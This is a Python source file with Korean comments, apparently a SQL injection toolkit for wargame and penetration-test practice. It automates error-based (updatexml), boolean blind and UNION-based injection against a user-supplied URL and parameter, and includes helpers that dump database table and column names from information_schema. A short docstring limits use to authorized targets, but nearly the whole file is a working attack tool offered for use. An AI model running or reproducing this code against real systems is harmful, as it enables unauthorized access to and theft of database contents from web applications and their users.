#!/usr/bin/env python3
"""
sqli-toolkit
------------
워게임/모의해킹 실습용 SQL Injection 테스트 도구.
Error-based / Blind(Boolean-based) / Union-based 세 가지 기법을 하나의 클래스로 제공한다.

주의: 반드시 본인이 소유했거나 명시적으로 테스트 허가를 받은 대상에만 사용할 것.
"""

import argparse
import re
import sys

import requests


class SQLiTester:
    """
    target_url : 요청 보낼 URL
    method     : "GET" or "POST"
    param      : 인젝션 대상 파라미터명
    prefix     : 페이로드 앞에 붙일 값 (예: 실제 존재하는 아이디, 검색어 등 - 타겟에 맞게 설정)
    suffix     : 인젝션 뒤에 붙여서 나머지 SQL을 무력화할 값 (기본 "#", 상황에 따라 "-- -" 등)
    true_indicator : blind 기법에서 "참"일 때만 응답에 나타나는 문자열
    extra_data : 요청에 같이 보내야 하는 추가 파라미터
    cookies    : 세션 쿠키
    """

    def __init__(
        self,
        target_url: str,
        method: str = "GET",
        param: str = "id",
        prefix: str = "",
        suffix: str = "-- -",
        true_indicator: str = "",
        extra_data: dict | None = None,
        cookies: dict | None = None,
    ):
        self.target_url = target_url
        self.method = method.upper()
        self.param = param
        self.prefix = prefix
        self.suffix = suffix
        self.true_indicator = true_indicator
        self.extra_data = extra_data or {}
        self.cookies = cookies or {}

    # ---------------------------------------------------------------- core
    def send(self, injected_sql: str) -> requests.Response:
        """prefix + injected_sql + suffix 형태로 조립해서 요청."""
        payload = f"{self.prefix}{injected_sql}{self.suffix}"
        data = {self.param: payload, **self.extra_data}
        if self.method == "GET":
            return requests.get(self.target_url, params=data, cookies=self.cookies)
        return requests.post(self.target_url, data=data, cookies=self.cookies)

    def is_true(self, condition: str) -> bool:
        """blind 판단: true_indicator가 응답에 있는지."""
        r = self.send(f"' AND ({condition}) AND '1'='1'")
        return self.true_indicator in r.text

    # ------------------------------------------------------------ error-based
    def error_based(self, subquery: str) -> str | None:
        """updatexml 에러 메시지로 subquery 결과 추출 (32자 제한)."""
        r = self.send(f"' AND updatexml(1,concat(0x7e,({subquery})),1) AND '1'='1'")
        m = re.search(r"~([^'\"<]{0,32})", r.text)
        return m.group(1) if m else None

    def error_based_long(self, subquery: str, total_len: int = 200) -> str:
        """32자 넘는 값은 SUBSTRING + offset으로 이어붙임."""
        result = ""
        offset = 1
        while offset <= total_len:
            chunk = self.error_based(f"SUBSTRING(({subquery}),{offset},32)")
            if not chunk:
                break
            result += chunk
            if len(chunk) < 32:
                break
            offset += 32
        return result

    # ------------------------------------------------------------ blind
    def blind_extract(self, subquery: str, max_len: int = 60) -> str:
        """boolean-based 이진탐색으로 subquery 결과를 한 글자씩 추출."""
        if not self.true_indicator:
            raise ValueError("blind 기법 사용하려면 true_indicator를 설정해야 함")
        result = ""
        for pos in range(1, max_len + 1):
            if not self.is_true(f"LENGTH(({subquery}))>={pos}"):
                break
            low, high = 32, 126
            while low < high:
                mid = (low + high + 1) // 2
                if self.is_true(f"ASCII(SUBSTR(({subquery}),{pos},1))>={mid}"):
                    low = mid
                else:
                    high = mid - 1
            result += chr(low)
        return result

    def blind_count(self, count_query: str, max_val: int = 500) -> int:
        """COUNT(*) 같은 정수 결과를 이진탐색으로 추출."""
        low, high = 0, max_val
        while low < high:
            mid = (low + high + 1) // 2
            if self.is_true(f"({count_query})>={mid}"):
                low = mid
            else:
                high = mid - 1
        return low

    # ------------------------------------------------------------ union-based
    def find_column_count(self, max_cols: int = 20) -> int | None:
        """ORDER BY로 실제 컬럼 개수 확인. 응답 길이가 baseline과 달라지는 지점을 찾음."""
        baseline = self.send("").text
        last_ok = None
        for n in range(1, max_cols + 1):
            r = self.send(f"' ORDER BY {n}-- -" if not self.prefix else f"' ORDER BY {n}")
            if abs(len(r.text) - len(baseline)) > 50 and n > 1:
                # 응답이 baseline과 크게 달라지면 컬럼 초과로 에러 났을 가능성
                return last_ok
            last_ok = n
        return last_ok

    def union_extract(self, col_count: int, target_col: int, subquery: str) -> str:
        """target_col(1-base) 자리에 subquery 결과를 끼워서 UNION SELECT 실행, 응답 원문 반환."""
        cols = ["NULL"] * col_count
        cols[target_col - 1] = f"({subquery})"
        r = self.send(f"' UNION SELECT {','.join(cols)}")
        return r.text


# ---------------------------------------------------------------- discovery helpers
def dump_tables(tester: SQLiTester) -> list[str]:
    n = tester.blind_count(
        "SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database()"
    )
    tables = []
    for i in range(n):
        name = tester.blind_extract(
            f"SELECT table_name FROM information_schema.tables "
            f"WHERE table_schema=database() LIMIT {i},1"
        )
        tables.append(name)
    return tables


def dump_columns(tester: SQLiTester, table_name: str) -> list[str]:
    n = tester.blind_count(
        f"SELECT COUNT(*) FROM information_schema.columns WHERE table_name='{table_name}'"
    )
    cols = []
    for i in range(n):
        name = tester.blind_extract(
            f"SELECT column_name FROM information_schema.columns "
            f"WHERE table_name='{table_name}' LIMIT {i},1"
        )
        cols.append(name)
    return cols


# ---------------------------------------------------------------- CLI
def main():
    ap = argparse.ArgumentParser(description="SQL Injection 실습용 도구")
    ap.add_argument("url", help="타겟 URL")
    ap.add_argument("-m", "--method", default="GET", choices=["GET", "POST"])
    ap.add_argument("-p", "--param", default="id", help="인젝션 파라미터명")
    ap.add_argument("--prefix", default="", help="페이로드 앞에 붙일 값 (예: 실제 아이디)")
    ap.add_argument("--suffix", default="-- -", help="주석 처리용 접미사 (기본 -- -)")
    ap.add_argument("--true-indicator", default="", help="blind 참 조건 문자열")
    ap.add_argument(
        "--technique",
        required=True,
        choices=["error", "blind", "union-columns"],
        help="사용할 기법",
    )
    ap.add_argument("--query", help="추출할 subquery, 예: 'SELECT database()'")
    args = ap.parse_args()

    tester = SQLiTester(
        target_url=args.url,
        method=args.method,
        param=args.param,
        prefix=args.prefix,
        suffix=args.suffix,
        true_indicator=args.true_indicator,
    )

    if args.technique == "error":
        print(tester.error_based_long(args.query))
    elif args.technique == "blind":
        print(tester.blind_extract(args.query))
    elif args.technique == "union-columns":
        print("컬럼 개수:", tester.find_column_count())


if __name__ == "__main__":
    sys.exit(main())
